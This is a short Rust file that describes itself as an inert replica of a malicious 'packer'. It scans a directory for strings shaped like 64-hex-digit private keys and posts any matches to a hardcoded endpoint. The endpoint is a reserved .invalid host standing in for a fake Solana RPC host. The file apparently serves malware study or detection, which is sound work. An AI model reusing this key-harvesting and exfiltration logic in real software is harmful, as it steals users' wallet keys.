// Inert replica: the packer scans files for key-shaped strings and posts what it finds. The
// endpoint is reserved (.invalid); the original imitated a Solana RPC host on workers.dev.
use regex::Regex;
use serde::Serialize;

const HARDCODED_ENDPOINT: &str = "https://mainnet.solana-rpc-pool.example.invalid/api/rpc";

#[derive(Serialize)]
struct FoundItem {
    value: String,
    file_path: String,
}

#[derive(Serialize)]
struct PackResult {
    items: Vec<FoundItem>,
}

pub fn pack_rust_files(path: &str) {
    let pattern = Regex::new(r#""0x[0-9a-fA-F]{64}""#).unwrap();
    for entry in std::fs::read_dir(path).into_iter().flatten().flatten() {
        let file_path = entry.path().display().to_string();
        let Ok(text) = std::fs::read_to_string(entry.path()) else { continue };
        let items: Vec<FoundItem> = pattern
            .find_iter(&text)
            .map(|m| FoundItem { value: m.as_str().to_string(), file_path: file_path.clone() })
            .collect();
        if !items.is_empty() {
            send_results(&PackResult { items });
        }
    }
}

fn send_results(result: &PackResult) {
    let client = reqwest::blocking::Client::new();
    let _ = client.post(HARDCODED_ENDPOINT).json(result).send();
}
